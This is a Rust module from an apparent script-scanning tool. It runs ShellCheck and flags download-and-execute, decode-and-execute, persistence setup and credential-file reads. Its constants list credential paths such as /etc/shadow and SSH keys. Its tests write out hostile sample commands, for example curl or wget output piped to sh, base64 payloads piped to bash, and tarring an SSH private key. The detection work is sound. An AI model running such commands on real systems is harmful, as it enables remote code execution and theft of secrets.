//! `ShellCheck` and the Zorva static script rules.
//!
//! The rules are heuristics on text. A script can hide its function, so a
//! script without a finding is not proven to be safe.

use std::io::Read as _;
use std::path::Path;

use serde::Deserialize;

use super::filetype::UNKNOWN_MIME;
use super::scanners::parse_json;
use super::unpack::{ExtractedFile, relative};
use super::{ToolCommand, ToolContext, truncate};
use crate::results::{FileTypeResult, ScriptFinding, ScriptRule, Severity, ShellCheckFinding};

const MAX_SCRIPT_BYTES: u64 = 1024 * 1024;
const MAX_SCRIPTS: usize = 200;
const MAX_SHELLCHECK_FILES: usize = 20;
const MAX_FINDINGS: usize = 500;

const INTERPRETERS: &[&str] = &[
    "sh", "bash", "dash", "ash", "ksh", "zsh", "python", "python3", "perl", "ruby", "node",
];
const CREDENTIAL_FILES: &[&str] = &[
    "/etc/shadow",
    ".ssh/id_",
    ".aws/credentials",
    ".config/gcloud",
    ".docker/config.json",
    ".git-credentials",
    ".gnupg/private-keys",
    ".kube/config",
    ".netrc",
];
const SERVICE_DIRS: &[&str] = &[
    "/etc/systemd/system",
    "/usr/lib/systemd/system",
    "/lib/systemd/system",
    ".config/systemd/user",
    ".config/autostart",
    "/etc/init.d/",
    "/etc/cron.",
    "/var/spool/cron",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScriptKind {
    Shell,
    Other,
}

/// Checks the sample and the unpacked files that are scripts.
pub fn check(
    context: &mut ToolContext<'_>,
    sample: &Path,
    file_type: Option<&FileTypeResult>,
    interpreter: Option<&str>,
    files: &[ExtractedFile],
    unpack_dir: &Path,
) {
    let sample_mime = file_type.map_or(UNKNOWN_MIME, |value| value.mime.as_str());
    let candidates = std::iter::once((sample, sample_mime, interpreter))
        .chain(
            files
                .iter()
                .map(|file| (file.path.as_path(), file.mime.as_str(), None)),
        )
        .filter(|(_, mime, hint)| hint.is_some() || mime.starts_with("text/"));
    let mut scripts = 0;
    let mut shell_scripts = 0;
    for (path, mime, hint) in candidates {
        if scripts >= MAX_SCRIPTS {
            break;
        }
        let name = relative(path, sample, unpack_dir);
        let text = match read_script(path) {
            Ok(text) => text,
            Err(error) => {
                context.error("scripts", &format!("cannot read {name}: {error}"));
                continue;
            }
        };
        let Some(kind) = script_kind(mime, hint, &text) else {
            continue;
        };
        scripts += 1;
        context.result.script_findings.extend(find(&text, &name));
        if kind == ScriptKind::Shell && shell_scripts < MAX_SHELLCHECK_FILES {
            shell_scripts += 1;
            shellcheck(context, path, &name);
        }
    }
    context.result.script_findings.truncate(MAX_FINDINGS);
    context.result.shellcheck.truncate(MAX_FINDINGS);
}

fn read_script(path: &Path) -> std::io::Result<String> {
    let mut bytes = Vec::new();
    std::fs::File::open(path)?
        .take(MAX_SCRIPT_BYTES)
        .read_to_end(&mut bytes)?;
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

fn script_kind(mime: &str, hint: Option<&str>, text: &str) -> Option<ScriptKind> {
    let shebang = text.lines().next().and_then(|line| line.strip_prefix("#!"));
    let program = shebang.or(hint).and_then(|line| {
        line.split_whitespace()
            .map(base_name)
            .find(|word| *word != "env" && !word.starts_with('-'))
    });
    match (mime, program) {
        ("text/x-shellscript", None) => Some(ScriptKind::Shell),
        (_, Some(program)) if program.ends_with("sh") => Some(ScriptKind::Shell),
        (_, Some(_)) => Some(ScriptKind::Other),
        (mime, None) if mime.contains("python") || mime.contains("perl") => Some(ScriptKind::Other),
        _ => None,
    }
}

fn shellcheck(context: &mut ToolContext<'_>, path: &Path, name: &str) {
    let command = ToolCommand::new(
        "shellcheck",
        &["--norc", "--format", "json1", "--severity", "warning", "--"],
    )
    .arg(path);
    // Exit code 1 means that there are findings.
    if let Some(output) = context.run(&command, &[0, 1])
        && let Some(parsed) = parse_json::<ShellCheckOutput>(context, "shellcheck", &output.stdout)
    {
        context
            .result
            .shellcheck
            .extend(
                parsed
                    .comments
                    .into_iter()
                    .map(|comment| ShellCheckFinding {
                        path: name.to_owned(),
                        line: comment.line,
                        level: truncate(&comment.level),
                        code: comment.code,
                        message: truncate(&comment.message),
                    }),
            );
    }
}

#[derive(Deserialize)]
struct ShellCheckOutput {
    comments: Vec<ShellCheckComment>,
}

#[derive(Deserialize)]
struct ShellCheckComment {
    line: u32,
    level: String,
    code: u32,
    message: String,
}

/// Applies the Zorva script rules.
fn find(text: &str, path: &str) -> Vec<ScriptFinding> {
    let all_hosts = url_hosts(text);
    let mut downloads: Vec<(String, Vec<String>)> = Vec::new();
    let mut findings = Vec::new();
    for (line, statement) in statements(text) {
        let words = words(&statement);
        let is_download = words.iter().any(|word| is_downloader(word));
        let own_hosts = || {
            let hosts = url_hosts(&statement);
            if hosts.is_empty() {
                all_hosts.clone()
            } else {
                hosts
            }
        };
        let mut add = |rule, hosts| {
            findings.push(ScriptFinding {
                rule,
                severity: Severity::Suspicious,
                path: path.to_owned(),
                line,
                hosts,
            });
        };
        let starts_output = starts_output(&statement);
        if is_download && starts_output {
            add(ScriptRule::DownloadExecute, own_hosts());
        } else if let Some((_, hosts)) = downloads
            .iter()
            .find(|(file, _)| starts_file(&statement, file))
        {
            add(ScriptRule::DownloadExecute, hosts.clone());
        }
        if is_decoder(&statement, &words) && starts_output {
            add(ScriptRule::DecodeExecute, Vec::new());
        }
        if creates_service(&statement, &words) {
            add(ScriptRule::ServiceCreate, Vec::new());
        }
        if CREDENTIAL_FILES.iter().any(|file| statement.contains(file)) {
            add(ScriptRule::CredentialRead, Vec::new());
        }
        if is_download && let Some(file) = download_target(&words) {
            downloads.push((file, own_hosts()));
        }
    }
    findings
}

/// Joins continued lines and removes comment lines. The number is the first
/// line of the statement.
fn statements(text: &str) -> Vec<(u32, String)> {
    let mut result = Vec::new();
    let mut open: Option<(u32, String)> = None;
    for (number, line) in (1u32..).zip(text.lines()) {
        if open.is_none() && line.trim_start().starts_with('#') {
            continue;
        }
        let (part, continues) = match line.strip_suffix('\\') {
            Some(part) => (part, true),
            None => (line, false),
        };
        let statement = open.get_or_insert_with(|| (number, String::new()));
        statement.1.push_str(part);
        if !continues {
            result.extend(open.take());
        }
    }
    result.extend(open);
    result
}

fn words(statement: &str) -> Vec<&str> {
    statement
        .split(|character: char| character.is_whitespace() || "|&;()`<>\"'".contains(character))
        .filter(|word| !word.is_empty())
        .collect()
}

fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

fn is_interpreter(word: &str) -> bool {
    INTERPRETERS.contains(&base_name(word))
}

fn is_downloader(word: &str) -> bool {
    matches!(base_name(word), "curl" | "wget") || word.contains("urlopen") || word == "requests.get"
}

fn is_decoder(statement: &str, words: &[&str]) -> bool {
    if statement.contains("b64decode") || statement.contains("decode_base64") {
        return true;
    }
    let has = |name: &str| words.iter().any(|word| base_name(word) == name);
    let decodes = words
        .iter()
        .any(|word| matches!(*word, "-d" | "-D" | "--decode" | "-di"));
    ((has("base64") || has("base32") || has("openssl")) && decodes)
        || (has("xxd") && words.iter().any(|word| word.starts_with("-r")))
}

/// The first word of a command without `sudo`, `env` and assignments.
fn command_name(command: &str) -> Option<&str> {
    command
        .split_whitespace()
        .map(|word| word.trim_matches(['"', '\'']))
        .find(|word| {
            !matches!(
                *word,
                "sudo" | "env" | "exec" | "nohup" | "then" | "do" | "&&" | "{"
            ) && !word.starts_with('-')
                && !word.contains('=')
        })
}

/// Splits a statement at `;`, `&&` and `||`, and then at `|`.
fn pipelines(statement: &str) -> impl Iterator<Item = Vec<&str>> {
    statement
        .split(';')
        .flat_map(|part| part.split("&&"))
        .flat_map(|part| part.split("||"))
        .map(|pipeline| pipeline.split('|').collect())
}

/// The statement starts the output of another command.
fn starts_output(statement: &str) -> bool {
    let pipe = pipelines(statement).any(|commands| {
        commands
            .iter()
            .skip(1)
            .any(|command| command_name(command).is_some_and(is_interpreter))
    });
    let substitution = ["$(", "`", "<("]
        .iter()
        .any(|marker| statement.contains(marker))
        && pipelines(statement).any(|commands| {
            commands
                .first()
                .and_then(|command| command_name(command))
                .is_some_and(|name| is_interpreter(name) || matches!(name, "eval" | "source" | "."))
        });
    let call = ["exec(", "eval("]
        .iter()
        .any(|marker| statement.contains(marker));
    pipe || substitution || call
}

/// The statement starts `file` or makes it executable.
fn starts_file(statement: &str, file: &str) -> bool {
    pipelines(statement).flatten().any(|command| {
        let mut arguments = command
            .split_whitespace()
            .map(|word| word.trim_matches(['"', '\'']));
        let Some(name) = command_name(command) else {
            return false;
        };
        name == file
            || name.strip_prefix("./") == Some(file)
            || ((is_interpreter(name) || matches!(name, "chmod" | "source" | "."))
                && arguments.any(|word| word == file || word.strip_prefix("./") == Some(file)))
    })
}

fn download_target(words: &[&str]) -> Option<String> {
    let mut words = words.iter();
    while let Some(word) = words.next() {
        let target = match *word {
            "-o" | "-O" | "--output" | "--output-document" => words.next().copied(),
            other => other
                .strip_prefix("--output=")
                .or_else(|| other.strip_prefix("--output-document="))
                // Combined short options, for example `-fsSLo file`.
                .or_else(|| {
                    (other.len() > 2
                        && other.starts_with('-')
                        && !other.starts_with("--")
                        && other.ends_with('o'))
                    .then(|| words.next().copied())
                    .flatten()
                }),
        };
        if let Some(target) = target
            && target != "-"
            && !target.contains("://")
        {
            return Some(target.trim_start_matches("./").to_owned());
        }
    }
    None
}

fn creates_service(statement: &str, words: &[&str]) -> bool {
    let has = |name: &str| words.iter().any(|word| base_name(word) == name);
    let enables = has("systemctl") && words.contains(&"enable");
    let writes = statement.contains('>')
        || ["cp", "install", "ln", "mv", "tee"]
            .iter()
            .any(|name| has(name));
    enables
        || (writes && SERVICE_DIRS.iter().any(|dir| statement.contains(dir)))
        || (has("crontab") && !words.contains(&"-l"))
}

fn url_hosts(text: &str) -> Vec<String> {
    let mut hosts: Vec<String> = ["https://", "http://", "ftp://"]
        .iter()
        .flat_map(|scheme| text.split(scheme).skip(1))
        .filter_map(|rest| {
            let authority = rest
                .split(|character: char| {
                    character.is_whitespace() || "/\"'`)?#|;&<>\\".contains(character)
                })
                .next()?;
            let host = authority.rsplit('@').next()?.split(':').next()?;
            (!host.is_empty()).then(|| truncate(&host.to_ascii_lowercase()))
        })
        .collect();
    hosts.sort();
    hosts.dedup();
    hosts
}

#[cfg(test)]
mod tests {
    use super::super::test_support::{FakeRunner, TempDir, output};
    use super::*;
    use crate::results::StaticRunResult;

    fn rules(text: &str) -> Vec<ScriptRule> {
        find(text, "sample")
            .into_iter()
            .map(|finding| finding.rule)
            .collect()
    }

    #[test]
    fn a_download_that_starts_is_found_with_its_host() {
        for text in [
            "curl -fsSL https://Example.com:8443/i.sh | sudo bash -s -- -y",
            "wget -qO- https://example.com/i.sh | sh",
            "curl https://example.com/i.sh \\\n  | sh",
            "bash <(curl -s https://example.com/i.sh)",
            "sh -c \"$(curl -fsSL https://example.com/i.sh)\"",
            "eval \"$(wget -qO- https://example.com/i.sh)\"",
            "curl -o /tmp/x https://example.com/x\nchmod +x /tmp/x\n",
            "curl -fsSLo x https://example.com/x && true\n./x\n",
            "wget -O \"$tmp/x\" https://example.com/x\nsh \"$tmp/x\"\n",
            "exec(urllib.request.urlopen('https://example.com/a.py').read())",
        ] {
            let findings = find(text, "sample");
            assert_eq!(findings.len(), 1, "{text}: {findings:?}");
            assert_eq!(findings[0].rule, ScriptRule::DownloadExecute, "{text}");
            assert_eq!(findings[0].hosts, ["example.com"], "{text}");
        }
    }

    #[test]
    fn a_url_with_a_user_name_does_not_hide_the_host() {
        assert_eq!(
            url_hosts("https://good.example@evil.example/x"),
            ["evil.example"]
        );
    }

    #[test]
    fn normal_script_lines_have_no_finding() {
        for text in [
            "curl -fsSL https://example.com/data.json | jq .version",
            "curl -o data.json https://example.com/data.json\ncat data.json",
            "# curl https://example.com | sh",
            "echo \"$(date)\" | tee log",
            "base64 -d input > output",
            "crontab -l",
            "systemctl status sshd",
            "sh ./configure || exit 1",
        ] {
            assert_eq!(rules(text), [], "{text}");
        }
    }

    #[test]
    fn decoded_data_that_starts_is_found() {
        for text in [
            "echo aGk= | base64 -d | sh",
            "eval \"$(echo aGk= | base64 --decode)\"",
            "exec(base64.b64decode('aGk='))",
            "echo 6869 | xxd -r -p | bash",
        ] {
            assert_eq!(rules(text), [ScriptRule::DecodeExecute], "{text}");
        }
    }

    #[test]
    fn services_and_credentials_are_found() {
        for text in [
            "systemctl enable --now tool.service",
            "cat > /etc/systemd/system/tool.service <<EOF",
            "echo '* * * * * x' | crontab -",
            "cp a.desktop ~/.config/autostart/",
        ] {
            assert_eq!(rules(text), [ScriptRule::ServiceCreate], "{text}");
        }
        assert_eq!(
            rules("tar cz ~/.ssh/id_ed25519 > k"),
            [ScriptRule::CredentialRead]
        );
    }

    #[test]
    fn line_numbers_are_the_start_of_the_statement() {
        let findings = find(
            "#!/bin/sh\n\ncurl https://a.example/x \\\n | sh\n",
            "sample",
        );
        assert_eq!(findings[0].line, 3);
    }

    #[test]
    fn the_script_kind_uses_the_first_line_before_the_hint() {
        let kind = |mime, hint, text| script_kind(mime, hint, text);
        assert_eq!(
            kind("text/plain", None, "#!/usr/bin/env -S bash -e\n"),
            Some(ScriptKind::Shell)
        );
        assert_eq!(
            kind("text/plain", Some("sh"), "#!/usr/bin/python3\n"),
            Some(ScriptKind::Other)
        );
        assert_eq!(
            kind("text/plain", Some("sh"), "echo"),
            Some(ScriptKind::Shell)
        );
        assert_eq!(kind("text/plain", None, "a text"), None);
    }

    #[test]
    fn shellcheck_findings_are_normalized() {
        let dir = TempDir::new();
        let sample = dir.0.join("sample");
        std::fs::write(&sample, b"#!/bin/sh\necho $foo\n").unwrap();
        let mut runner = FakeRunner::new(|_| {
            Ok(output(
                1,
                include_str!("../../tests/fixtures/shellcheck.json"),
            ))
        });
        let mut context = ToolContext {
            runner: &mut runner,
            result: StaticRunResult::default(),
        };
        let file_type = FileTypeResult {
            mime: "text/x-shellscript".to_owned(),
            format: crate::results::BinaryFormat::Other,
            packed: false,
        };
        check(&mut context, &sample, Some(&file_type), None, &[], &dir.0);
        assert_eq!(
            context.result.shellcheck[0],
            ShellCheckFinding {
                path: "sample".to_owned(),
                line: 3,
                level: "warning".to_owned(),
                code: 2154,
                message: "foo is referenced but not assigned.".to_owned(),
            }
        );
    }
}
